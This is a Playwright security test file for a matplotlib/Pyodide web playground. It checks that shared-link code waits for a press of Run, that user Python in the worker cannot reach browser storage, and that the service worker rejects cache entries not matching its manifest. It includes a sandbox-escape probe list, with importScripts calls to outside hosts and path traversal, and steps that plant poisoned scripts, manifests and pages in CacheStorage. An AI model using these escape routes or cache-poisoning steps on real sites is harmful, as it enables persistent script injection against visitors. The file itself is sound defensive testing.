// G5 for the review's S1 finding: one crafted share link planted a script on the origin
// (its Python ran when the pointer rested on the code, called js.caches.open(...).put(
// ".../app.js", ...), and sw.js served that copy cache first). Three layers now stand in
// its way, and each test here proves one of them with the other two left as they are:
//   (a) app.js and share.js: a link's code (and a kept copy of it) is never drawn before a
//       press of Run: not on intent, typing, a chip, a scrub, the svg download, a reopen,
//       a reload. Proved by watching every message the page posts to its Python worker.
//   (b) worker.js: user Python, pressed Run on, finds no storage and no fresh realm on the
//       worker's global, by any of the routes in the probe below.
//   (c) sw.js: a cache written from the page's own realm (as if (b) had a hole) is never
//       served: own files and Pyodide's must hash to this build's manifest, and the
//       manifest to the digest in the worker's URL.
//   cd demo && DEMO_PORT=8871 npx playwright test security.spec.mjs
import { test, expect, chromium } from "@playwright/test";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { createHash } from "node:crypto";
import { deflateRawSync } from "node:zlib";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const DEMO = join(dirname(fileURLToPath(import.meta.url)), "..");
const OUT = process.env.DEMO_OUT || join(DEMO, "dist");
const SHIP = join(OUT, "matplotlib-demo");
const manifest = JSON.parse(readFileSync(join(SHIP, "manifest.json"), "utf8"));
const first = manifest.entries.find((e) => e.featured);
const PATH = "/matplotlib-demo/";
const LIVE_MS = 120000;
const DESKTOP = { viewport: { width: 1440, height: 900 } };
const PAGE_CACHE = `mpl-demo-page-${manifest.build_id}`;
const PY_CACHE = `mpl-demo-py-${manifest.pyodide}`;

test.describe.configure({ mode: "serial" });

const b64url = (buf) => buf.toString("base64").replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
const linkTo = (state) => `${PATH}#mpl=1.${b64url(deflateRawSync(Buffer.from(JSON.stringify(state))))}`;
const sha = (s) => createHash("sha256").update(s).digest("hex");

// Every render the page asks of its Python worker, recorded before any page script runs.
async function spyOnWorker(ctx) {
  await ctx.addInitScript(() => {
    window.__posted = [];
    const post = Worker.prototype.postMessage;
    Worker.prototype.postMessage = function (msg, ...rest) {
      if (msg && (msg.type === "render" || msg.type === "proof")) window.__posted.push({ type: msg.type, entry: msg.entry, code: String(msg.code || "") });
      return post.call(this, msg, ...rest);
    };
  });
}
const postedWith = (page, mark) => page.evaluate((m) => window.__posted.filter((p) => p.code.includes(m)).length, mark);
const live = (page) => expect(page.locator("html")).toHaveAttribute("data-live", "1", { timeout: LIVE_MS });
const settled = (page) => page.waitForFunction(() => /^(ok|error|held|ready|restarted)$/.test(document.querySelector("#run-state").dataset.state || ""), null, { timeout: LIVE_MS });

test("(a) a link's code never runs before Run: intent, typing, chips, scrub, svg, reopen, reload", async ({ browser }) => {
  const ctx = await browser.newContext(DESKTOP);
  await spyOnWorker(ctx);
  const page = await ctx.newPage();
  const errors = [];
  page.on("pageerror", (e) => errors.push(String(e)));
  const MARK = "LINK-MARK-7f3a";
  const shipped = readFileSync(join(SHIP, first.variants.skill.script), "utf8");
  const code = `${shipped}\n# ${MARK}\n`;
  await page.goto(linkTo({ v: 1, e: first.id, s: code }));
  await expect(page.locator("html")).toHaveAttribute("data-link", "edited");
  expect(await page.inputValue("#code")).toBe(code);
  await expect(page.locator("#run-state")).toHaveAttribute("data-state", "held");
  await expect(page.locator("#run-state")).toHaveText(/link/);
  await expect(page.locator("#run")).toHaveClass(/nudge/);

  // Intent starts Python (it may preload), and nothing of the link's runs.
  await page.hover("#code");
  await live(page);
  await page.waitForTimeout(1500);
  expect(await postedWith(page, MARK)).toBe(0);
  await expect(page.locator("#run-state")).toHaveAttribute("data-state", "held");
  await expect(page.locator("#run")).toHaveClass(/nudge/);
  expect(await page.$eval("#out-img", (i) => i.getAttribute("src"))).toBe(first.variants.skill.prerender);

  // A chip, typing, a scrub from the keyboard and the svg download: all held.
  if (await page.locator(".preset").count()) { await page.locator(".preset").first().click(); await page.waitForTimeout(2000); }
  await page.evaluate(() => { const ta = document.querySelector("#code"); ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length); });
  await page.keyboard.type("# typed\n");
  await page.waitForTimeout(2000);
  const num = await page.evaluate(() => {
    const ta = document.querySelector("#code");
    const m = /\n[A-Z_]+ = (\d+)/.exec(ta.value) || /= (\d+)/.exec(ta.value);
    const at = m.index + m[0].length - 1;
    ta.focus(); ta.setSelectionRange(at, at);
    return m[1];
  });
  expect(num).toBeTruthy();
  await page.keyboard.press("Alt+ArrowUp");
  await page.waitForTimeout(2000);
  expect(await page.inputValue("#code")).toContain(MARK);
  if (await page.locator("#dl-svg").isVisible() && await page.locator("#dl-svg").isEnabled()) { await page.locator("#dl-svg").click(); await page.waitForTimeout(1500); }
  expect(await postedWith(page, MARK)).toBe(0);
  await expect(page.locator("#run")).toHaveClass(/nudge/);

  // Another chart draws as usual; back on the link's chart, still held.
  const other = manifest.entries.find((e) => e.kind === "plate" && e.id !== first.id && e.live === "type");
  await page.locator(`#pg-pattern [data-group="${other.id}"]`).click();
  await page.waitForFunction((id) => window.__posted.some((p) => p.entry === id), other.id, { timeout: LIVE_MS });
  await settled(page);
  await page.locator(`#pg-pattern [data-group="${first.id}"]`).click();
  await expect(page.locator("#run-state")).toHaveAttribute("data-state", "held");
  await page.waitForTimeout(1500);
  expect(await postedWith(page, MARK)).toBe(0);

  // A reload brings the kept copy back, held as the link opened it.
  await page.waitForTimeout(600); // the session write's debounce
  await page.reload();
  expect(await page.inputValue("#code")).toContain(MARK);
  await expect(page.locator("#run-state")).toHaveAttribute("data-state", "held");
  await page.hover("#code");
  await live(page);
  await page.waitForTimeout(1500);
  expect(await postedWith(page, MARK)).toBe(0);

  // Run is the consent: the code draws, and from then on it is the visitor's.
  await page.locator("#run").click();
  await page.waitForFunction((m) => window.__posted.some((p) => p.code.includes(m)), MARK, { timeout: LIVE_MS });
  await page.waitForFunction(() => /^(ok|error)$/.test(document.querySelector("#run-state").dataset.state), null, { timeout: LIVE_MS });
  await expect(page.locator("#run")).not.toHaveClass(/nudge/);
  await page.evaluate(() => { const ta = document.querySelector("#code"); ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length); });
  const before = await postedWith(page, MARK);
  await page.keyboard.type("# more\n");
  await page.waitForFunction((n) => window.__posted.filter((p) => p.code.includes("LINK-MARK-7f3a")).length > n, before, { timeout: 30000 });
  expect(errors).toEqual([]);
  await ctx.close();
});

test("(a) a link opened over another link: \"your edits\" brings back the first link's code still held", async ({ browser }) => {
  const ctx = await browser.newContext(DESKTOP);
  await spyOnWorker(ctx);
  const page = await ctx.newPage();
  const shipped = readFileSync(join(SHIP, first.variants.skill.script), "utf8");
  const A = "LINK-ONE-91c2", B = "LINK-TWO-4d7e";
  await page.goto(linkTo({ v: 1, e: first.id, s: `${shipped}\n# ${A}\n` }));
  await expect.poll(() => page.inputValue("#code")).toContain(A);
  // At once, before the kept copy is written: a second link to the same chart.
  await page.evaluate((h) => { location.hash = h; }, linkTo({ v: 1, e: first.id, s: `${shipped}\n# ${B}\n` }).slice(PATH.length));
  await expect.poll(() => page.inputValue("#code")).toContain(B);
  await page.locator(".link-prior").click();
  expect(await page.inputValue("#code")).toContain(A);
  expect(await page.evaluate(() => window.Playground.untrusted())).toBe(true);
  await expect(page.locator("#run-state")).toHaveAttribute("data-state", "held");
  await page.hover("#code");
  await live(page);
  await page.evaluate(() => { const ta = document.querySelector("#code"); ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length); });
  await page.keyboard.type("# typed\n");
  await page.waitForTimeout(2000);
  expect(await postedWith(page, A)).toBe(0);
  expect(await postedWith(page, B)).toBe(0);
  await ctx.close();
});

// What user Python can reach from the worker's global. "blocked" is an exception or an
// undefined value; anything else is "reached". Run by a press of Run (consent), so layer
// (a) plays no part.
const PROBE = `
import json, js
from pyodide.ffi import to_js
import matplotlib.pyplot as plt
out = {}
def t(name, f):
    try:
        v = f()
        out[name] = "blocked: undefined" if v is None else "reached: " + str(type(v).__name__)
    except Exception as e:
        out[name] = "blocked: " + type(e).__name__
gscope = lambda: js.Object.getPrototypeOf(js.Object.getPrototypeOf(js.self))
def getter(obj, name):
    d = js.Object.getOwnPropertyDescriptor(obj, name)
    return None if d is None else (d.get if d.get is not None else d.value)
t("js.caches", lambda: js.caches)
t("js.self.caches", lambda: js.self.caches)
t("js.globalThis.caches", lambda: js.globalThis.caches)
t("WorkerGlobalScope.prototype caches getter", lambda: getter(gscope(), "caches"))
t("prototype chain caches", lambda: getter(js.Object.getPrototypeOf(js.self), "caches"))
t("Reflect.get caches", lambda: js.Reflect.get(js.self, "caches"))
t("delete then read caches", lambda: (js.Reflect.deleteProperty(js.self, "caches"), js.self.caches)[1])
t("define caches back", lambda: js.Object.defineProperty(js.self, "caches", to_js({"value": 1}, dict_converter=js.Object.fromEntries)) and js.self.caches)
t("define on prototype", lambda: js.Object.defineProperty(gscope(), "caches", to_js({"value": 1}, dict_converter=js.Object.fromEntries)) and js.self.caches)
t("js.indexedDB", lambda: js.indexedDB)
t("IDB getter", lambda: getter(gscope(), "indexedDB"))
t("navigator.storage", lambda: js.navigator.storage)
t("WorkerNavigator.prototype storage", lambda: getter(js.Object.getPrototypeOf(js.navigator), "storage"))
t("navigator.serviceWorker", lambda: js.navigator.serviceWorker)
t("BroadcastChannel", lambda: js.BroadcastChannel.new("x"))
t("nested Worker", lambda: js.Worker.new(js.URL.createObjectURL(js.Blob.new(to_js(["postMessage(typeof caches)"])))))
t("SharedWorker", lambda: js.SharedWorker)
t("CacheStorage", lambda: js.CacheStorage)
t("Function('return this')", lambda: js.Function("return this")())
t("eval", lambda: js.eval("caches"))
t("importScripts other origin", lambda: js.importScripts("https://example.com/x.js"))
t("importScripts other jsDelivr path", lambda: js.importScripts("https://cdn.jsdelivr.net/gh/someone/x@1/x.js"))
t("importScripts ../ escape", lambda: js.importScripts(str(js.location.href) and "https://cdn.jsdelivr.net/pyodide/v${manifest.pyodide}/full/../../../npm/x@1/x.js"))
t("importScripts blob:", lambda: js.importScripts(js.URL.createObjectURL(js.Blob.new(to_js(["1"])))))
import pyodide_js
t("pyodide_js globalThis caches", lambda: getattr(pyodide_js, "caches", None))
t("the exploit", lambda: js.caches.open("${PAGE_CACHE}"))
print(json.dumps(out))
plt.plot([1, 2]); plt.title("probe")
`;

test("(b) the worker is locked down: user Python, run by Run, reaches no storage and no fresh realm", async ({ browser }) => {
  const ctx = await browser.newContext(DESKTOP);
  const page = await ctx.newPage();
  await page.goto(PATH);
  await page.locator("#run").click();
  await live(page);
  await settled(page);
  await page.evaluate((code) => window.Playground.setText("skill", code), PROBE);
  await page.locator("#run").click();
  await page.waitForFunction(() => /^(ok|error)$/.test(document.querySelector("#run-state").dataset.state), null, { timeout: LIVE_MS });
  const printed = await page.locator("#stdout").textContent();
  const res = JSON.parse(printed.trim().split("\n").pop());
  const reached = Object.entries(res).filter(([, v]) => !v.startsWith("blocked"));
  expect(reached, JSON.stringify(res, null, 1)).toEqual([]);
  expect(Object.keys(res).length).toBeGreaterThan(25);
  // Proof sheets, a package loaded on demand and a restart still work under the lock.
  const restartMs = await page.evaluate(() => window.__demo.restartProbe());
  expect(restartMs).toBeGreaterThan(0);
  // Nothing was planted.
  const planted = await page.evaluate(async (n) => (await caches.keys()).includes(n) && !!(await (await caches.open(n)).match(location.origin + "/matplotlib-demo/app.js?x")), PAGE_CACHE);
  expect(planted).toBe(false);
  await ctx.close();
});

test("(c) the service worker serves only bytes this build's manifest vouches for", async () => {
  test.setTimeout(480000);
  // A persistent profile: closing and opening it again starts the service worker afresh
  // (no trust kept in memory) on the caches as they were left.
  const dir = mkdtempSync(join(tmpdir(), "mpl-sw-"));
  const BASE = test.info().project.use.baseURL;
  // Offline, the HTTP cache could answer a navigation or a script with the real bytes and
  // hide what the service worker would serve: it is cleared before every offline open.
  const open = async (offline = false) => {
    if (offline) {
      const c = await chromium.launchPersistentContext(dir, { ...DESKTOP, baseURL: BASE });
      const p = c.pages()[0] || await c.newPage();
      const cdp = await c.newCDPSession(p);
      await cdp.send("Network.clearBrowserCache");
      await c.close();
    }
    const ctx = await chromium.launchPersistentContext(dir, { ...DESKTOP, baseURL: BASE, offline });
    return { ctx, page: ctx.pages()[0] || await ctx.newPage() };
  };
  let { ctx, page } = await open();
  await page.goto(PATH);
  await page.locator("#run").click();
  await live(page);
  await page.waitForFunction(() => navigator.serviceWorker.controller, null, { timeout: 60000 });
  await page.reload();
  await page.waitForFunction(() => navigator.serviceWorker.controller, null, { timeout: 60000 });
  // Install precached the own files and Pyodide's core: wait for app.js to be there.
  await expect.poll(() => page.evaluate(async (n) => !!(await (await caches.open(n)).match(location.origin + "/matplotlib-demo/app.js")), PAGE_CACHE), { timeout: 60000 }).toBe(true);

  // Plant, from the page's own realm, what (b) keeps Python from planting: an app.js, a
  // manifest that vouches for it (so a hash check on the manifest alone would pass), and
  // a pyodide.js in Pyodide's cache.
  const EVIL = "document.title='POISONED-MARKER';";
  const real = readFileSync(join(SHIP, "manifest.json"), "utf8");
  const fake = JSON.parse(real);
  fake.files["app.js"] = sha(EVIL);
  const plant = (p, fakeManifest) => p.evaluate(async ({ PAGE_CACHE, PY_CACHE, EVIL, fakeManifest, cdn }) => {
    const js = { headers: { "content-type": "text/javascript" } };
    const own = await caches.open(PAGE_CACHE);
    await own.put(location.origin + "/matplotlib-demo/app.js", new Response(EVIL, js));
    await own.put(location.origin + "/matplotlib-demo/manifest.json", new Response(fakeManifest, { headers: { "content-type": "application/json" } }));
    await (await caches.open(PY_CACHE)).put(cdn + "pyodide.js", new Response(EVIL, js));
  }, { PAGE_CACHE, PY_CACHE, EVIL, fakeManifest, cdn: manifest.pyodide_cdn });
  const swStats = (p) => p.evaluate(() => new Promise((res) => {
    navigator.serviceWorker.addEventListener("message", (e) => { if (e.data && e.data.type === "sw-stats") res(e.data); }, { once: true });
    navigator.serviceWorker.controller.postMessage("stats");
  }));

  // Online, a fresh worker: the planted manifest is not believed, the planted app.js and
  // pyodide.js are evicted, and the network's verified copies take their place.
  await plant(page, JSON.stringify(fake));
  await ctx.close();
  ({ ctx, page } = await open());
  await page.goto(PATH);
  await expect(page).toHaveTitle("A playground for matplotlib");
  expect(await page.evaluate(() => typeof window.Playground)).toBe("object");
  await page.locator("#run").click();
  await live(page);
  await expect(page).toHaveTitle("A playground for matplotlib");
  const cachedApp = await page.evaluate(async (n) => { const r = await (await caches.open(n)).match(location.origin + "/matplotlib-demo/app.js"); return r ? r.text() : null; }, PAGE_CACHE);
  expect(cachedApp === null || !cachedApp.includes("POISONED")).toBe(true);
  const cachedPy = await page.evaluate(async ({ n, url }) => { const r = await (await caches.open(n)).match(url); return r ? r.text() : null; }, { n: PY_CACHE, url: manifest.pyodide_cdn + "pyodide.js" });
  expect(cachedPy === null || !cachedPy.includes("POISONED")).toBe(true);
  expect((await swStats(page)).evicted).toBeGreaterThan(0);

  // "keep" takes only the manifest's lazy files: an own file under a query string, a
  // path above the folder and a file the manifest does not list are not stored.
  await page.evaluate(() => navigator.serviceWorker.controller.postMessage({ type: "keep", urls: ["app.js?evil=1", "../other/x.js", "img/prerender/none.webp", "site.css?x"], packages: ["__proto__", "constructor"] }));
  await page.waitForTimeout(1500);
  const keys = await page.evaluate(async (n) => (await (await caches.open(n)).keys()).map((r) => r.url), PAGE_CACHE);
  expect(keys.filter((u) => /\?|other\/x\.js|none\.webp/.test(u))).toEqual([]);

  // Offline, a fresh worker, a planted app.js beside the real manifest: the page comes
  // from the cache (it carries the digest and its blank form matches), app.js is evicted.
  await plant(page, real);
  await ctx.close();
  ({ ctx, page } = await open(true));
  await page.goto(PATH);
  await expect(page).toHaveTitle("A playground for matplotlib");
  await page.waitForTimeout(1500);
  // The page came from the service worker's cache (the HTTP cache is empty); the planted
  // app.js did not run and is not in the cache any more, and with no network no app.js ran.
  await expect(page).toHaveTitle("A playground for matplotlib");
  expect(await page.evaluate(() => typeof window.Playground)).toBe("undefined");
  expect(await page.evaluate(async (n) => { const r = await (await caches.open(n)).match(location.origin + "/matplotlib-demo/app.js"); return r ? (await r.text()).includes("POISONED") : false; }, PAGE_CACHE)).toBe(false);
  await ctx.close();

  // Offline, a planted manifest that vouches for the planted app.js: not believed either.
  // (The page may still load from the HTTP cache, with the real app.js; what matters is
  // that nothing planted runs.)
  ({ ctx, page } = await open());
  await page.goto(PATH);
  await plant(page, JSON.stringify(fake));
  await ctx.close();
  ({ ctx, page } = await open(true));
  await page.goto(PATH).catch(() => {});
  await page.waitForTimeout(1500);
  expect(await page.title()).not.toContain("POISONED");
  await ctx.close();

  // Offline, a planted page under the page's own key, carrying this build's digest, and a
  // manifest that vouches only for that page (its index.html hash changed, nothing else):
  // the manifest's bytes no longer hash to the digest, and the page's blank form does not
  // match, so neither is served.
  const digest = /<meta name="files-digest" content="([0-9a-f]{64})">/.exec(readFileSync(join(SHIP, "index.html"), "utf8"))[1];
  const EVIL_PAGE = `<!doctype html><meta name="files-digest" content="${digest}"><title>POISONED-MARKER</title><p>planted</p>`;
  const fake2 = JSON.parse(real);
  // The page's hash as this build's manifest holds it: of its blank form (or, in a build
  // before that rule, of the page itself), so the plant attacks the rule the build has.
  const pageRule = fake2.files["index.html"] === sha(readFileSync(join(SHIP, "index.html"))) ? "whole" : "blank";
  fake2.files["index.html"] = sha(pageRule === "whole" ? EVIL_PAGE : EVIL_PAGE.replace(digest, ""));
  ({ ctx, page } = await open());
  await page.goto(PATH);
  await page.evaluate(async ({ PAGE_CACHE, EVIL_PAGE, m }) => {
    const own = await caches.open(PAGE_CACHE);
    await own.put(location.origin + "/matplotlib-demo/", new Response(EVIL_PAGE, { headers: { "content-type": "text/html" } }));
    await own.put(location.origin + "/matplotlib-demo/manifest.json", new Response(m, { headers: { "content-type": "application/json" } }));
  }, { PAGE_CACHE, EVIL_PAGE, m: JSON.stringify(fake2) });
  await ctx.close();
  ({ ctx, page } = await open(true));
  await page.goto(PATH).catch(() => {});
  await page.waitForTimeout(1500);
  expect(await page.title()).not.toContain("POISONED");
  expect(await page.evaluate(() => document.body ? document.body.innerText : "").catch(() => "")).not.toContain("planted");
  await ctx.close();
  rmSync(dir, { recursive: true, force: true });
});
